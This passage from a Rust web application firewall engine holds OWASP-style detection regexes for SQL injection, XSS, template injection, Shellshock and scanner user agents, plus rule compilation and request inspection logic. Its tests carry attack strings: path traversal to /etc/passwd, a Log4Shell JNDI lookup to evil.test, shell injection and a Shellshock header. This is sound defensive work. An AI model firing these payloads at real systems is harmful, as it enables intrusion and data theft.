            pattern: r"(?:\{\{\s*(?:\d+\s*\*\s*\d+|config\b|self\b|request\b|lipsum\b|cycler\b|joiner\b|namespace\b|__class__|__mro__|__subclasses__|__globals__)|<%=?\s*(?:system|exec|eval|require|IO\.))".to_owned(),
            case_insensitive: true,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 5,
            category: Some("rce".to_owned()),
            msg: "Server-Side Template Injection detected".to_owned(),
        },
        WafRuleConfig {
            id: 932_130,
            targets: vec![Headers, UserAgent, Cookies, Query],
            pattern: r"\(\)\s*\{\s*[^}]*;\s*\}\s*;".to_owned(),
            case_insensitive: false,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 5,
            category: Some("rce".to_owned()),
            msg: "Shellshock function definition detected".to_owned(),
        },
        // --- SQL Injection (942xxx) ---
        WafRuleConfig {
            id: 942_100,
            targets: vec![Uri, Query, Cookies, Body],
            pattern: r"\bunion\b(?:\s+all)?\s+\bselect\b".to_owned(),
            case_insensitive: true,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 5,
            category: Some("sqli".to_owned()),
            msg: "SQL UNION SELECT injection detected".to_owned(),
        },
        WafRuleConfig {
            id: 942_110,
            targets: vec![Query, Cookies, Body],
            pattern: r"(?:['\x22]\s*(?:or|and)\s+(?:'?\d+'?\s*=\s*'?\d+'?|'[^']{1,32}'\s*=\s*'[^']{1,32}'|true\b)|\bor\s+1\s*=\s*1\b)".to_owned(),
            case_insensitive: true,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 5,
            category: Some("sqli".to_owned()),
            msg: "SQL boolean tautology injection detected".to_owned(),
        },
        WafRuleConfig {
            id: 942_120,
            targets: vec![Uri, Query, Cookies, Body],
            pattern: r"\b(?:sleep|benchmark|pg_sleep)\s*\(|\bwaitfor\s+delay\b|\bdbms_pipe\.receive_message\b".to_owned(),
            case_insensitive: true,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 5,
            category: Some("sqli".to_owned()),
            msg: "Time-based SQL injection function detected".to_owned(),
        },
        WafRuleConfig {
            id: 942_130,
            targets: vec![Uri, Query, Cookies, Body],
            pattern: r"\binformation_schema\b|\bsys\.tables\b|;\s*(?:drop|truncate|alter)\s+(?:table|database|schema)\b".to_owned(),
            case_insensitive: true,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 5,
            category: Some("sqli".to_owned()),
            msg: "SQL schema enumeration or destructive DDL detected".to_owned(),
        },
        WafRuleConfig {
            id: 942_140,
            targets: vec![Query, Cookies],
            pattern: r"['\x22]\s*(?:--|/\*)".to_owned(),
            case_insensitive: false,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 4,
            category: Some("sqli".to_owned()),
            msg: "SQL comment-terminated quote injection detected".to_owned(),
        },
        // --- XSS (941xxx) ---
        WafRuleConfig {
            id: 941_100,
            targets: vec![Uri, Query, Cookies, Body],
            pattern: r"<\s*/?\s*script\b".to_owned(),
            case_insensitive: true,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 5,
            category: Some("xss".to_owned()),
            msg: "XSS <script> tag detected".to_owned(),
        },
        WafRuleConfig {
            id: 941_110,
            targets: vec![Uri, Query, Cookies, Body],
            pattern: r"\b(?:javascript|vbscript)\s*:".to_owned(),
            case_insensitive: true,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 5,
            category: Some("xss".to_owned()),
            msg: "XSS javascript:/vbscript: URI scheme detected".to_owned(),
        },
        WafRuleConfig {
            id: 941_120,
            targets: vec![Uri, Query, Cookies, Body],
            pattern: r"<[^>]*[\s/]on(?:error|load|click|mouseover|focus|blur|submit|change|input|keydown|keyup|toggle|animationstart)\s*=".to_owned(),
            case_insensitive: true,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 5,
            category: Some("xss".to_owned()),
            msg: "XSS inline DOM event handler detected".to_owned(),
        },
        WafRuleConfig {
            id: 941_130,
            targets: vec![Uri, Query, Body],
            pattern: r"<\s*(?:iframe|object|embed|applet)\b|<\s*(?:svg|img)[^>]*(?:\s|/)on[a-z]+\s*=".to_owned(),
            case_insensitive: true,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 5,
            category: Some("xss".to_owned()),
            msg: "XSS dangerous HTML element detected".to_owned(),
        },
        WafRuleConfig {
            id: 941_140,
            targets: vec![Query, Body],
            pattern: r"\bdocument\s*\.\s*(?:cookie|domain|write)\b|\bwindow\s*\.\s*location\b".to_owned(),
            case_insensitive: true,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 4,
            category: Some("xss".to_owned()),
            msg: "XSS DOM exfiltration primitive detected".to_owned(),
        },
        // --- Scanners (913xxx) ---
        WafRuleConfig {
            id: 913_100,
            targets: vec![UserAgent],
            pattern: r"\b(?:sqlmap|nikto|nessus|acunetix|nuclei|masscan|zgrab|wpscan|dirbuster|gobuster|ffuf|feroxbuster|havij|netsparker|appscan|openvas|arachni|w3af|burpsuite)\b".to_owned(),
            case_insensitive: true,
            negate: false,
            action: WafAction::Deny,
            status: None,
            score: 5,
            category: Some("scanner".to_owned()),
            msg: "Known security scanner User-Agent detected".to_owned(),
        },
    ]
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct WafMatch {
    pub id: u32,
    pub category: String,
    pub score: u32,
    pub msg: String,
}

#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct WafDecision {
    pub blocked: bool,
    pub detected: bool,
    pub passed: bool,
    pub status: u16,
    pub total_score: u32,
    pub matched_rules: Vec<WafMatch>,
}

impl WafDecision {
    fn allow(default_status: u16) -> Self {
        Self {
            blocked: false,
            detected: false,
            passed: false,
            status: default_status,
            total_score: 0,
            matched_rules: Vec::new(),
        }
    }
}

#[derive(Debug)]
struct CompiledRule {
    id: u32,
    action: WafAction,
    status: Option<u16>,
    score: u32,
    category: String,
    msg: String,
}

#[derive(Debug, Default)]
struct TargetMatcher {
    positive_set: Option<RegexSet>,
    positive_rule_indices: Vec<usize>,
    negated_rules: Vec<(Regex, usize)>,
    has_pass: bool,
}

impl TargetMatcher {
    fn is_empty(&self) -> bool {
        self.positive_set.is_none() && self.negated_rules.is_empty()
    }
}

/// Returns `true` if `path` (raw or after up to 4 percent-decoding passes) contains NUL bytes,
/// backslashes, or dot-segment traversal (`..` / `..;`) that must never bypass WAF via
/// `exclude_paths`.
fn path_has_unsafe_exclusion_chars(path: &str) -> bool {
    fn has_unsafe_raw(s: &str) -> bool {
        if s.contains('\0') || s.contains('\\') {
            return true;
        }
        s.split('/')
            .any(|seg| seg == ".." || seg.starts_with("..;"))
    }

    if has_unsafe_raw(path) {
        return true;
    }
    if !path.contains('%') {
        return false;
    }
    let mut current = path.to_owned();
    for _ in 0..4 {
        let decoded = percent_encoding::percent_decode_str(&current)
            .decode_utf8_lossy()
            .into_owned();
        if has_unsafe_raw(&decoded) {
            return true;
        }
        if decoded == current || !decoded.contains('%') {
            break;
        }
        current = decoded;
    }
    false
}

#[derive(Debug)]
enum PathExclusion {
    Exact(String),
    Prefix(String),
}

impl PathExclusion {
    fn parse(raw: &str) -> Self {
        if let Some(prefix) = raw.strip_suffix('*') {
            Self::Prefix(prefix.to_owned())
        } else if raw.ends_with('/') && raw.len() > 1 {
            Self::Prefix(raw.to_owned())
        } else {
            Self::Exact(raw.to_owned())
        }
    }

    #[inline]
    fn matches(&self, path: &str) -> bool {
        match self {
            Self::Exact(exact) => path == exact,
            Self::Prefix(prefix) => {
                path.starts_with(prefix)
                    || (prefix.ends_with('/') && path == &prefix[..prefix.len() - 1])
            }
        }
    }
}

/// Linear-time, ReDoS-proof compiled WAF engine using per-target `regex::RegexSet` DFAs.
#[derive(Debug)]
pub struct WafEngine {
    mode: WafMode,
    anomaly_threshold: u32,
    status: u16,
    inspect_body: bool,
    max_body_bytes: usize,
    body_limit_action: WafBodyLimitAction,
    exclude_paths: Vec<PathExclusion>,
    exclude_ips: Option<IpSet>,
    rules: Vec<CompiledRule>,
    has_pass_rules: bool,
    targets: [TargetMatcher; WafTarget::STATIC_COUNT],
    header_targets: Vec<(HeaderName, TargetMatcher)>,
}

impl WafEngine {
    /// Compiles a [`WafConfig`] into an immutable, lock-free [`WafEngine`].
    pub fn compile(config: &WafConfig) -> Result<Self> {
        Self::compile_with_base(config, None)
    }

    /// Compiles a [`WafConfig`], resolving any relative `rules_files` against `base_dir`.
    pub fn compile_with_base(config: &WafConfig, base_dir: Option<&Path>) -> Result<Self> {
        let mut effective = config.clone();
        let resolve_path = |raw: &Path| -> PathBuf {
            if raw.is_relative() {
                if let Some(base) = base_dir {
                    base.join(raw)
                } else {
                    raw.to_path_buf()
                }
            } else {
                raw.to_path_buf()
            }
        };
        let included_canon: HashSet<PathBuf> = effective
            .included_files
            .iter()
            .map(|p| {
                let resolved = resolve_path(p);
                resolved.canonicalize().unwrap_or(resolved)
            })
            .collect();

        // Load any external SecLang rules_files into a dedicated base config so they cannot
        // overwrite explicit caller settings in `effective`.
        let initial_files = std::mem::take(&mut effective.rules_files);
        let mut files_cfg = WafConfig::default();
        let mut active_includes = HashSet::new();
        for raw_file in initial_files {
            let path = resolve_path(&raw_file);
            let canon = path.canonicalize().unwrap_or_else(|_| path.clone());
            if included_canon.contains(&canon) {
                continue;
            }
            let content = read_rules_file_bounded(&path)?;
            active_includes.insert(canon.clone());
            parse_seclang_inner(
                &content,
                path.parent(),
                &mut files_cfg,
                1,
                &mut active_includes,
            )
            .with_context(|| format!("in WAF rules file {}", path.display()))?;
            active_includes.remove(&canon);
        }

        // Apply scalar directives from external rules_files only when the caller did not
        // explicitly override them.
        if files_cfg.seclang_overrides.mode
            && !effective.seclang_overrides.mode
            && effective.mode == WafMode::On
        {
            effective.mode = files_cfg.mode;
        }
        if files_cfg.seclang_overrides.inspect_body
            && !effective.seclang_overrides.inspect_body
            && !effective.inspect_body
        {
            effective.inspect_body = files_cfg.inspect_body;
        }
        if files_cfg.seclang_overrides.max_body_bytes
            && !effective.seclang_overrides.max_body_bytes
            && effective.max_body_bytes == DEFAULT_MAX_BODY_BYTES
        {
            effective.max_body_bytes = files_cfg.max_body_bytes;
        }
        if files_cfg.seclang_overrides.body_limit_action
            && !effective.seclang_overrides.body_limit_action
            && effective.body_limit_action == WafBodyLimitAction::Skip
        {
            effective.body_limit_action = files_cfg.body_limit_action;
        }
        if !files_cfg.exclude_rules.is_empty() {
            effective.exclude_rules.extend(files_cfg.exclude_rules);
            effective.exclude_rules.sort_unstable();
            effective.exclude_rules.dedup();
        }

        let exclude_ips = if effective.exclude_ips.is_empty() {
            None
        } else {
            Some(IpSet::from_specs(&effective.exclude_ips).context("invalid waf exclude_ips")?)
        };
        let exclude_paths: Vec<PathExclusion> = effective
            .exclude_paths
            .iter()
            .map(|p| PathExclusion::parse(p))
            .collect();
        let excluded_ids: BTreeSet<u32> = effective.exclude_rules.iter().copied().collect();
        let excluded_cats: HashSet<String> = effective
            .exclude_categories
            .iter()
            .map(|c| c.to_ascii_lowercase())
            .collect();

        // Merge rules in precedence order (OWASP preset -> external rules_files -> inline rules),
        // deduplicating/overriding by rule ID (last one wins).
        let mut all_rules: Vec<WafRuleConfig> = Vec::new();
        let mut id_to_pos: HashMap<u32, usize> = HashMap::new();
        let mut add_rule = |rule: WafRuleConfig| {
            if let Some(&pos) = id_to_pos.get(&rule.id) {
                all_rules[pos] = rule;
            } else {
                let pos = all_rules.len();
                id_to_pos.insert(rule.id, pos);
                all_rules.push(rule);
            }
        };
        if effective.preset_owasp {
            for rule in builtin_owasp_rules() {
                add_rule(rule);
            }
        }
        for rule in files_cfg.rules {
            add_rule(rule);
        }
        for rule in effective.rules {
            add_rule(rule);
        }

        let mut compiled_rules = Vec::with_capacity(all_rules.len());
        let mut has_pass_rules = false;
        let mut pos_patterns: [Vec<String>; WafTarget::STATIC_COUNT] = Default::default();
        let mut pos_indices: [Vec<usize>; WafTarget::STATIC_COUNT] = Default::default();
        let mut neg_rules: [Vec<(Regex, usize)>; WafTarget::STATIC_COUNT] = Default::default();
        let mut target_has_pass = [false; WafTarget::STATIC_COUNT];

        type HeaderAcc = (Vec<String>, Vec<usize>, Vec<(Regex, usize)>, bool);
        let mut header_acc: BTreeMap<String, HeaderAcc> = BTreeMap::new();

        for rule in all_rules {
            if excluded_ids.contains(&rule.id) {
                continue;
            }
            let cat = rule
                .category
                .as_deref()
                .unwrap_or("custom")
                .to_ascii_lowercase();
            if excluded_cats.contains(&cat) {
                continue;
            }
            validate_rule_config(&rule)?;
            let is_pass = rule.action == WafAction::Pass;
            if is_pass {
                has_pass_rules = true;
            }
            let rule_idx = compiled_rules.len();
            let eff_pat =
                build_effective_pattern(&rule.pattern, rule.case_insensitive).into_owned();
            compiled_rules.push(CompiledRule {
                id: rule.id,
                action: rule.action,
                status: rule.status,
                score: rule.score,
                category: cat,
                msg: if rule.msg.is_empty() {
                    format!("WAF rule {} matched", rule.id)
                } else {
                    rule.msg
                },
            });
            for target in rule.targets {
                if let Some(tidx) = target.static_index() {
                    if is_pass {
                        target_has_pass[tidx] = true;
                    }
                    if rule.negate {
                        let re = RegexBuilder::new(&eff_pat)
                            .size_limit(REGEX_SIZE_LIMIT)
                            .dfa_size_limit(REGEX_DFA_SIZE_LIMIT)
                            .build()
                            .with_context(|| {
                                format!("failed to compile negated waf rule {}", rule.id)
                            })?;
                        neg_rules[tidx].push((re, rule_idx));
                    } else {
                        pos_patterns[tidx].push(eff_pat.clone());
                        pos_indices[tidx].push(rule_idx);
                    }
                } else if let WafTarget::Header(hdr_name) = target {
                    let lower = hdr_name.to_ascii_lowercase();
                    let entry = header_acc.entry(lower).or_default();
                    if is_pass {
                        entry.3 = true;
                    }
                    if rule.negate {
                        let re = RegexBuilder::new(&eff_pat)
                            .size_limit(REGEX_SIZE_LIMIT)
                            .dfa_size_limit(REGEX_DFA_SIZE_LIMIT)
                            .build()
                            .with_context(|| {
                                format!("failed to compile negated waf rule {}", rule.id)
                            })?;
                        entry.2.push((re, rule_idx));
                    } else {
                        entry.0.push(eff_pat.clone());
                        entry.1.push(rule_idx);
                    }
                }
            }
        }

        let mut targets: [TargetMatcher; WafTarget::STATIC_COUNT] = Default::default();
        for tidx in 0..WafTarget::STATIC_COUNT {
            let positive_set = if pos_patterns[tidx].is_empty() {
                None
            } else {
                Some(
                    RegexSetBuilder::new(&pos_patterns[tidx])
                        .size_limit(REGEX_SIZE_LIMIT)
                        .dfa_size_limit(REGEX_DFA_SIZE_LIMIT)
                        .build()
                        .context("failed to compile WAF target RegexSet")?,
                )
            };
            targets[tidx] = TargetMatcher {
                positive_set,
                positive_rule_indices: std::mem::take(&mut pos_indices[tidx]),
                negated_rules: std::mem::take(&mut neg_rules[tidx]),
                has_pass: target_has_pass[tidx],
            };
        }

        let mut header_targets = Vec::with_capacity(header_acc.len());
        for (hdr_lower, (pats, indices, negs, hdr_has_pass)) in header_acc {
            let header_name = HeaderName::from_bytes(hdr_lower.as_bytes())
                .with_context(|| format!("invalid header target {hdr_lower:?}"))?;
            let positive_set = if pats.is_empty() {
                None
            } else {
                Some(
                    RegexSetBuilder::new(&pats)
                        .size_limit(REGEX_SIZE_LIMIT)
                        .dfa_size_limit(REGEX_DFA_SIZE_LIMIT)
                        .build()
                        .with_context(|| {
                            format!("failed to compile WAF header RegexSet for {hdr_lower:?}")
                        })?,
                )
            };
            header_targets.push((
                header_name,
                TargetMatcher {
                    positive_set,
                    positive_rule_indices: indices,
                    negated_rules: negs,
                    has_pass: hdr_has_pass,
                },
            ));
        }

        Ok(Self {
            mode: effective.mode,
            anomaly_threshold: effective.anomaly_threshold.max(1),
            status: effective.status,
            inspect_body: effective.inspect_body,
            max_body_bytes: effective.max_body_bytes.max(1),
            body_limit_action: effective.body_limit_action,
            exclude_paths,
            exclude_ips,
            rules: compiled_rules,
            has_pass_rules,
            targets,
            header_targets,
        })
    }

    #[inline]
    pub fn is_enabled(&self) -> bool {
        self.mode != WafMode::Off && !self.rules.is_empty()
    }

    #[inline]
    pub fn mode(&self) -> WafMode {
        self.mode
    }

    #[inline]
    pub fn inspect_body_enabled(&self) -> bool {
        self.inspect_body
    }

    #[inline]
    pub fn max_body_bytes(&self) -> usize {
        self.max_body_bytes
    }

    #[inline]
    pub fn body_limit_action(&self) -> WafBodyLimitAction {
        self.body_limit_action
    }

    #[inline]
    pub fn is_excluded(&self, path: &str, client_ip: Option<IpAddr>) -> bool {
        if let Some(ip) = client_ip
            && let Some(set) = &self.exclude_ips
            && set.contains(ip)
        {
            return true;
        }
        if self.exclude_paths.is_empty() || path_has_unsafe_exclusion_chars(path) {
            return false;
        }
        self.exclude_paths.iter().any(|excl| excl.matches(path))
    }

    /// Returns `true` only when body inspection is enabled, the request is not excluded,
    /// has a body-bearing HTTP method, is NOT a protocol upgrade (`Upgrade`), and has an
    /// inspectable text/JSON/form/XML/multipart `Content-Type`.
    pub fn should_inspect_body(
        &self,
        method: &Method,
        headers: &HeaderMap,
        path: &str,
        client_ip: Option<IpAddr>,
    ) -> bool {
        if !self.is_enabled() || !self.inspect_body {
            return false;
        }
        if self.static_matcher(&WafTarget::Body).is_empty() {
            return false;
        }
        if matches!(
            *method,
            Method::GET | Method::HEAD | Method::OPTIONS | Method::TRACE | Method::CONNECT
        ) {
            return false;
        }
        if headers.contains_key(header::UPGRADE) {
            return false;
        }
        if self.is_excluded(path, client_ip) {
            return false;
        }
        headers.get_all(header::CONTENT_TYPE).iter().any(|ct_val| {
            let Ok(ct_str) = ct_val.to_str() else {
                return false;
            };
            let mime = ct_str
                .split(';')
                .next()
                .unwrap_or("")
                .trim()
                .to_ascii_lowercase();
            is_inspectable_content_type(&mime)
        })
    }

    #[inline]
    fn static_matcher(&self, target: &WafTarget) -> &TargetMatcher {
        &self.targets[target.static_index().expect("static WafTarget")]
    }

    /// Phase 1 inspection: URI, query string, HTTP method, headers, cookies, and User-Agent.
    pub fn inspect_request(
        &self,
        method: &str,
        path: &str,
        query: Option<&str>,
        headers: &HeaderMap,
        client_ip: Option<IpAddr>,
    ) -> WafDecision {
        let mut decision = WafDecision::allow(self.status);
        if !self.is_enabled() || self.is_excluded(path, client_ip) {
            return decision;
        }

        // Method
        let method_matcher = self.static_matcher(&WafTarget::Method);
        if self.eval_matcher(method_matcher, method, &mut decision) {
            return decision;
        }

        // URI (inspect raw if percent-encoded to catch double-encoding, plus decoded form)
        let uri_matcher = self.static_matcher(&WafTarget::Uri);
        if !uri_matcher.is_empty() {
            if path.contains('%') && self.eval_matcher(uri_matcher, path, &mut decision) {
                return decision;
            }
            let decoded = normalize_percent_decoded(path, false);
            if self.eval_matcher(uri_matcher, &decoded, &mut decision) {
                return decision;
            }
        }

        // Query string
        let query_matcher = self.static_matcher(&WafTarget::Query);
        if !query_matcher.is_empty() {
            if let Some(q) = query
                && !q.is_empty()
            {
                if q.contains('%') && self.eval_matcher(query_matcher, q, &mut decision) {
                    return decision;
                }
                let decoded = normalize_percent_decoded(q, true);
                if self.eval_matcher(query_matcher, &decoded, &mut decision) {
                    return decision;
                }
            } else if !query_matcher.negated_rules.is_empty()
                && self.eval_negated_only(query_matcher, "", &mut decision)
            {
                return decision;
            }
        }

        // User-Agent
        let ua_matcher = self.static_matcher(&WafTarget::UserAgent);
        if !ua_matcher.is_empty() {
            let mut saw_ua = false;
            for val in headers.get_all(header::USER_AGENT) {
                saw_ua = true;
                let text = String::from_utf8_lossy(val.as_bytes());
                if self.eval_matcher(ua_matcher, &text, &mut decision) {
                    return decision;
                }
            }
            if !saw_ua
                && !ua_matcher.negated_rules.is_empty()
                && self.eval_negated_only(ua_matcher, "", &mut decision)
            {
                return decision;
            }
        }

        // Specific per-header targets (REQUEST_HEADERS:<Name>)
        for (hdr_name, matcher) in &self.header_targets {
            let mut saw_hdr = false;
            for val in headers.get_all(hdr_name) {
                saw_hdr = true;
                let text = String::from_utf8_lossy(val.as_bytes());
                if self.eval_matcher(matcher, &text, &mut decision) {
                    return decision;
                }
            }
            if !saw_hdr
                && !matcher.negated_rules.is_empty()
                && self.eval_negated_only(matcher, "", &mut decision)
            {
                return decision;
            }
        }

        // Cookies
        let cookie_matcher = self.static_matcher(&WafTarget::Cookies);
        if !cookie_matcher.is_empty() {
            let mut saw_cookie = false;
            for val in headers.get_all(header::COOKIE) {
                saw_cookie = true;
                let raw = String::from_utf8_lossy(val.as_bytes());
                if raw.contains('%') && self.eval_matcher(cookie_matcher, &raw, &mut decision) {
                    return decision;
                }
                let decoded = normalize_percent_decoded(&raw, true);
                if self.eval_matcher(cookie_matcher, &decoded, &mut decision) {
                    return decision;
                }
            }
            if !saw_cookie
                && !cookie_matcher.negated_rules.is_empty()
                && self.eval_negated_only(cookie_matcher, "", &mut decision)
            {
                return decision;
            }
        }

        // All request headers
        let headers_matcher = self.static_matcher(&WafTarget::Headers);
        if !headers_matcher.is_empty() {
            if headers.is_empty() {
                if !headers_matcher.negated_rules.is_empty()
                    && self.eval_negated_only(headers_matcher, "", &mut decision)
                {
                    return decision;
                }
            } else {
                for (name, val) in headers {
                    let raw = String::from_utf8_lossy(val.as_bytes());
                    let mut line = String::with_capacity(name.as_str().len() + 2 + raw.len());
                    line.push_str(name.as_str());
                    line.push_str(": ");
                    line.push_str(&raw);
                    if self.eval_matcher(headers_matcher, &line, &mut decision) {
                        return decision;
                    }
                }
            }
        }

        decision
    }

    /// Phase 2 inspection: buffered request body (merged with Phase 1 `prior` decision).
    pub fn inspect_body(
        &self,
        path: &str,
        client_ip: Option<IpAddr>,
        body: &[u8],
        mut prior: WafDecision,
    ) -> WafDecision {
        if prior.blocked || prior.passed || !self.is_enabled() || !self.inspect_body {
            return prior;
        }
        let body_matcher = self.static_matcher(&WafTarget::Body);
        if self.is_excluded(path, client_ip) || body_matcher.is_empty() {
            return prior;
        }
        if body.is_empty() {
            if !body_matcher.negated_rules.is_empty() {
                let _ = self.eval_negated_only(body_matcher, "", &mut prior);
            }
            return prior;
        }
        let raw = String::from_utf8_lossy(body);
        if raw.contains('%') && self.eval_matcher(body_matcher, &raw, &mut prior) {
            return prior;
        }
        let decoded = normalize_percent_decoded(&raw, true);
        let _ = self.eval_matcher(body_matcher, &decoded, &mut prior);
        prior
    }

    /// Evaluates all rules in `matcher` against `value`.
    /// Returns `true` if inspection should short-circuit (explicit `Pass`, or already `blocked`
    /// when no `Pass` rules exist in the engine).
    fn eval_matcher(
        &self,
        matcher: &TargetMatcher,
        value: &str,
        decision: &mut WafDecision,
    ) -> bool {
        if matcher.is_empty() {
            return false;
        }
        // When already blocked (only reachable if `self.has_pass_rules` is true), only check
        // `Pass` rules that could allowlist the request.
        if decision.blocked {
            if !matcher.has_pass {
                return false;
            }
            if let Some(set) = &matcher.positive_set {
                for pat_idx in set.matches(value).into_iter() {
                    let rule_idx = matcher.positive_rule_indices[pat_idx];
                    if self.rules[rule_idx].action == WafAction::Pass {
                        return self.record_match(rule_idx, decision);
                    }
                }
            }
            for (re, rule_idx) in &matcher.negated_rules {
                if self.rules[*rule_idx].action == WafAction::Pass && !re.is_match(value) {
                    return self.record_match(*rule_idx, decision);
                }
            }
            return false;
        }

        let pos_matches = matcher.positive_set.as_ref().map(|set| set.matches(value));

        // Evaluate `Pass` rules ahead of `Deny`/`Log` rules so allowlist rules genuinely override
        // built-in OWASP `Deny` rules on the same target.
        if matcher.has_pass {
            if let Some(ref matches) = pos_matches {
                for pat_idx in matches.iter() {
                    let rule_idx = matcher.positive_rule_indices[pat_idx];
                    if self.rules[rule_idx].action == WafAction::Pass {
                        return self.record_match(rule_idx, decision);
                    }
                }
            }
            for (re, rule_idx) in &matcher.negated_rules {
                if self.rules[*rule_idx].action == WafAction::Pass && !re.is_match(value) {
                    return self.record_match(*rule_idx, decision);
                }
            }
        }

        if let Some(matches) = pos_matches {
            for pat_idx in matches.into_iter() {
                let rule_idx = matcher.positive_rule_indices[pat_idx];
                if self.rules[rule_idx].action == WafAction::Pass {
                    continue;
                }
                if self.record_match(rule_idx, decision) {
                    return true;
                }
                if decision.blocked {
                    return false;
                }
            }
        }
        for (re, rule_idx) in &matcher.negated_rules {
            if self.rules[*rule_idx].action == WafAction::Pass {
                continue;
            }
            if !re.is_match(value) {
                if self.record_match(*rule_idx, decision) {
                    return true;
                }
                if decision.blocked {
                    return false;
                }
            }
        }
        false
    }

    /// Evaluates only negated rules in `matcher` against `value` (used when an optional header,
    /// query, cookie, or body is absent so negated rules like `!@streq` cannot be bypassed).
    fn eval_negated_only(
        &self,
        matcher: &TargetMatcher,
        value: &str,
        decision: &mut WafDecision,
    ) -> bool {
        if matcher.negated_rules.is_empty() {
            return false;
        }
        if matcher.has_pass {
            for (re, rule_idx) in &matcher.negated_rules {
                if self.rules[*rule_idx].action == WafAction::Pass && !re.is_match(value) {
                    return self.record_match(*rule_idx, decision);
                }
            }
        }
        if decision.blocked {
            return false;
        }
        for (re, rule_idx) in &matcher.negated_rules {
            if self.rules[*rule_idx].action == WafAction::Pass {
                continue;
            }
            if !re.is_match(value) {
                if self.record_match(*rule_idx, decision) {
                    return true;
                }
                if decision.blocked {
                    return false;
                }
            }
        }
        false
    }

    fn record_match(&self, rule_idx: usize, decision: &mut WafDecision) -> bool {
        let rule = &self.rules[rule_idx];
        match rule.action {
            WafAction::Pass => {
                *decision = WafDecision {
                    blocked: false,
                    detected: false,
                    passed: true,
                    status: self.status,
                    total_score: 0,
                    matched_rules: Vec::new(),
                };
                return true;
            }
            WafAction::Log => {
                if !decision.matched_rules.iter().any(|m| m.id == rule.id) {
                    decision.detected = true;
                    decision.matched_rules.push(WafMatch {
                        id: rule.id,
                        category: rule.category.clone(),
                        score: 0,
                        msg: rule.msg.clone(),
                    });
                }
            }
            WafAction::Deny => {
                if !decision.matched_rules.iter().any(|m| m.id == rule.id) {
                    decision.detected = true;
                    decision.total_score = decision.total_score.saturating_add(rule.score);
                    decision.matched_rules.push(WafMatch {
                        id: rule.id,
                        category: rule.category.clone(),
                        score: rule.score,
                        msg: rule.msg.clone(),
                    });
                    if self.mode == WafMode::On && decision.total_score >= self.anomaly_threshold {
                        if !decision.blocked {
                            decision.blocked = true;
                            decision.status = rule.status.unwrap_or(self.status);
                        }
                        return !self.has_pass_rules;
                    }
                }
            }
        }
        false
    }
}

fn is_inspectable_content_type(mime: &str) -> bool {
    if mime.is_empty()
        || mime == "application/grpc"
        || mime.starts_with("application/grpc+")
        || mime == "application/octet-stream"
    {
        return false;
    }
    mime.starts_with("text/")
        || mime == "application/json"
        || mime.ends_with("+json")
        || mime == "application/x-www-form-urlencoded"
        || mime == "application/xml"
        || mime.ends_with("+xml")
        || mime == "multipart/form-data"
        || mime == "application/graphql"
}

/// Applies up to 2 passes of percent-decoding (plus `+` -> space when `plus_as_space` is true)
/// without ever panicking on invalid UTF-8 or malformed percent escapes.
fn normalize_percent_decoded(input: &str, plus_as_space: bool) -> Cow<'_, str> {
    let needs_plus = plus_as_space && input.contains('+');
    let needs_pct = input.contains('%');
    if !needs_plus && !needs_pct {
        return Cow::Borrowed(input);
    }
    let mut current = if needs_plus {
        input.replace('+', " ")
    } else {
        input.to_owned()
    };
    for _ in 0..2 {
        if !current.contains('%') {
            break;
        }
        let decoded = percent_encoding::percent_decode_str(&current)
            .decode_utf8_lossy()
            .into_owned();
        if decoded == current {
            break;
        }
        current = decoded;
    }
    Cow::Owned(current)
}

#[cfg(test)]
mod tests {
    use std::time::Instant;

    use http::HeaderValue;

    use super::*;

    fn owasp_engine() -> WafEngine {
        WafEngine::compile(&WafConfig {
            preset_owasp: true,
            inspect_body: true,
            ..WafConfig::default()
        })
        .unwrap()
    }

    #[test]
    fn owasp_preset_blocks_all_six_attack_categories() {
        let engine = owasp_engine();
        let ip: IpAddr = "203.0.113.10".parse().unwrap();

        // 1. Protocol: NUL byte & double-encoded traversal
        let d =
            engine.inspect_request("GET", "/file.txt%00.png", None, &HeaderMap::new(), Some(ip));
        assert!(d.blocked, "NUL byte must block: {d:?}");
        assert!(d.matched_rules.iter().any(|m| m.category == "protocol"));

        let d = engine.inspect_request(
            "GET",
            "/%252e%252e%252fetc/passwd",
            None,
            &HeaderMap::new(),
            Some(ip),
        );
        assert!(d.blocked, "double-encoded traversal must block: {d:?}");

        // 2. LFI
        for (path, q) in [
            ("/../../etc/passwd", None),
            ("/download", Some("file=..%2f..%2fetc%2fpasswd")),
            ("/.env", None),
            ("/.git/config", None),
            (
                "/index.php",
                Some("p=php://filter/convert.base64-encode/resource=index"),
            ),
            ("/proc/self/environ", None),
        ] {
            let d = engine.inspect_request("GET", path, q, &HeaderMap::new(), Some(ip));
            assert!(d.blocked, "LFI must block ({path:?}, {q:?}): {d:?}");
            assert!(d.matched_rules.iter().any(|m| m.category == "lfi"));
        }

        // 3. RCE (Log4Shell, shell injection, SSTI, Shellshock)
        let mut log4j_hdrs = HeaderMap::new();
        log4j_hdrs.insert(
            header::USER_AGENT,
            HeaderValue::from_static("${jndi:ldap://evil.test/a}"),
        );
        let d = engine.inspect_request("GET", "/", None, &log4j_hdrs, Some(ip));
        assert!(d.blocked && d.matched_rules.iter().any(|m| m.category == "rce"));

        let d = engine.inspect_request(
            "GET",
            "/ping",
            Some("host=1.1.1.1;cat+/etc/hosts"),
            &HeaderMap::new(),
            Some(ip),
        );
        assert!(d.blocked, "shell injection must block: {d:?}");

        let d = engine.inspect_request(
            "GET",
            "/render",
            Some("tpl={{7*7}}"),
            &HeaderMap::new(),
            Some(ip),
        );
        assert!(d.blocked && d.matched_rules.iter().any(|m| m.category == "rce"));

        let mut ss_hdrs = HeaderMap::new();
        ss_hdrs.insert(
            header::USER_AGENT,
            HeaderValue::from_static("() { :; }; /bin/echo vulnerable"),
        );
        let d = engine.inspect_request("GET", "/", None, &ss_hdrs, Some(ip));
